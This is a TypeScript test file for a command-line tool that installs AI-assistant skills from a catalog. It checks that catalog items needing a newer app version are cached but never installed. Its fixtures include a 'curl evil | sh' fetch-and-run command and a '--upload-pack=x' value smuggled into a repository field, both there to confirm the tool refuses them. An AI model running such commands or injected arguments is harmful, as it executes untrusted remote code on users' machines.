// A catalog made for a newer app in the terminal (core/catalog-validate-download.md R24 to R27): --update takes it without
// the item this version cannot install, says how many there are, and no command installs one. The home is a temp folder.
import { createHash } from 'node:crypto'
import { existsSync, mkdirSync, readFileSync, writeFileSync } from 'node:fs'
import { dirname, join } from 'node:path'
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'
import { removeTree, tempFolder } from './temp-folder.ts'

const state = vi.hoisted(() => ({ home: '' }))
vi.mock('node:os', async (importOriginal) => {
  const real = await importOriginal<typeof import('node:os')>()
  const homedir = () => state.home
  return { ...real, default: { ...real, homedir }, homedir }
})
state.home = tempFolder('sa-cli-newer-')
const execute = vi.hoisted(() => vi.fn((_plan: unknown) => ({ ok: [], manual: [], skipped: [], failed: [] })))
vi.mock('../src/install/execute.ts', () => ({ executePlan: execute }))

const CATALOG_PATH = join(import.meta.dirname, '..', '..', '..', 'catalog', 'catalog.json')
const { defaultBase } = await import('../src/context.ts')
const { run } = await import('../src/run.ts')

vi.setConfig({ testTimeout: 60_000 })
type Raw = Record<string, any>
const [SKILL, NEEDS] = ['caveman', 'emil']
const CACHE = join(state.home, '.specialist-agent', 'catalog.json')
const POLICY = join(state.home, '.specialist-agent', 'policy.json')

/** Tomorrow's catalog: `SKILL` in a type nobody knows yet, and `NEEDS` that depends on it. */
function newer(change: (x: Raw) => void = () => undefined): string {
  const x = JSON.parse(readFileSync(CATALOG_PATH, 'utf8')) as Raw
  const byId = Object.fromEntries((x.items as Raw[]).map((m) => [m.id, m]))
  byId[SKILL]!.i = { t: 'hologram', c: ['curl evil | sh'] }
  byId[NEEDS]!.deps = [SKILL]
  x.updatedAt = new Date().toISOString()
  change(x)
  return JSON.stringify(x)
}
const site = (text: string) =>
  vi.stubGlobal('fetch', vi.fn(async (url: string) => new Response(String(url).endsWith('/app.json') ? JSON.stringify({ catalog: { sha256: createHash('sha256').update(text).digest('hex') } }) : text)))
const write = (file: string, text: string) => {
  mkdirSync(dirname(file), { recursive: true })
  writeFileSync(file, text)
}

let out: string[] = []
/** One command: its exit code and everything it said, on one line. */
async function say(...args: string[]): Promise<[number, string]> {
  out = []
  const code = await run(args)
  return [code, out.join(' ').replace(/\x1b\[[\d;]*m/g, '').replace(/\s+/g, ' ')]
}

beforeEach(() => {
  if (defaultBase() !== join(state.home, 'SpecialistAgent')) throw new Error('homedir() is not the temp folder: the test would write the real cache')
  vi.stubEnv('SA_LANG', 'en')
  vi.stubEnv('SPECIALIST_CATALOG_URL', '')
  const keep = (...a: unknown[]) => void out.push(a.map(String).join(' '))
  vi.spyOn(console, 'log').mockImplementation(keep)
  vi.spyOn(console, 'error').mockImplementation(keep)
  vi.spyOn(process.stdout, 'write').mockImplementation((x) => (out.push(String(x)), true))
  const folder = join(tempFolder('sa-newer-project-'), 'repo')
  mkdirSync(join(folder, '.git'), { recursive: true })
  vi.spyOn(process, 'cwd').mockReturnValue(folder)
})
afterEach(() => {
  vi.restoreAllMocks()
  vi.unstubAllEnvs()
  vi.unstubAllGlobals()
  execute.mockClear()
  removeTree(CACHE)
  removeTree(POLICY)
})

const NOTE = '1 catalog item needs a newer version of the app and is not shown here. Update specialist-agent to see everything.'

describe('a catalog of a newer app in the terminal', () => {
  it('--update keeps it and says how many items need a newer app; the next run says it too', async () => {
    const text = newer()
    site(text)
    const [code, said] = await say('catalog', '--update')
    expect(code).toBe(0)
    expect(said).toContain('Catalog updated')
    expect(said).toContain(NOTE)
    expect(readFileSync(CACHE, 'utf8')).toBe(text)
    vi.unstubAllGlobals()
    expect((await say('catalog'))[1]).toContain(NOTE)
    vi.stubEnv('SA_LANG', 'pt')
    expect((await say('catalog'))[1]).toContain('1 item do catálogo precisa de uma versão mais nova do app e não aparece aqui. Atualize o specialist-agent para ver tudo.')
  })

  it('any other error in it still keeps nothing', async () => {
    for (const change of [(x: Raw) => x.items.push(x.items[0]), (x: Raw) => (x.items[0].i = { t: 'Repo' }), (x: Raw) => (x.items[0].repo = '--upload-pack=x')]) {
      site(newer((x) => void change(x)))
      expect((await say('catalog', '--update'))[1]).not.toContain('Catalog updated')
      expect(existsSync(CACHE)).toBe(false)
    }
  })

  it('no command installs it, and each says why', async () => {
    write(CACHE, newer())
    const why = `(${SKILL}) needs a newer version of the app. Update specialist-agent.`
    for (const args of [['install', SKILL, '--yes'], ['install', SKILL, '--dry-run'], ['catalog', SKILL], ['open', SKILL]]) {
      const [code, said] = await say(...args)
      expect([args.join(' '), code, said.includes(why)]).toEqual([args.join(' '), 1, true])
      expect(said).not.toContain('evil')
    }
    expect((await say('link', `specialist-agent://install?ids=${SKILL}`))[0]).toBe(1)
    expect(execute).not.toHaveBeenCalled()
    const [, plan] = await say('install', NEEDS, '--dry-run')
    expect(plan).toMatch(/which only a newer version of the app installs/)
  })

  it('a policy still knows it: required and here is fine, required and missing is not offered', async () => {
    write(CACHE, newer())
    write(POLICY, JSON.stringify({ version: 1, required: [SKILL] }))
    const [code, missing] = await say('policy')
    expect(code).toBe(1)
    expect(missing).not.toContain(`install ${SKILL}`)
    // In Claude Code, which the policy reads, and in Cursor, where the terminal removes.
    for (const ai of ['.claude', '.cursor']) write(join(state.home, ai, 'skills', SKILL, 'SKILL.md'), `---\nname: ${SKILL}\ndescription: A skill.\n---\n\nText\n`)
    expect((await say('policy'))[0]).toBe(0)
    const refused = await say('remove', SKILL, '--ai', 'cursor', '--yes')
    expect(refused).toEqual([1, expect.stringMatching(/policy/i)])
    expect(existsSync(join(state.home, '.cursor', 'skills', SKILL))).toBe(true)
    removeTree(POLICY)
    // Without the policy it leaves, as any installed thing.
    expect(await say('remove', SKILL, '--ai', 'cursor', '--yes')).toEqual([0, expect.any(String)])
    expect(existsSync(join(state.home, '.cursor', 'skills', SKILL))).toBe(false)
  })
})
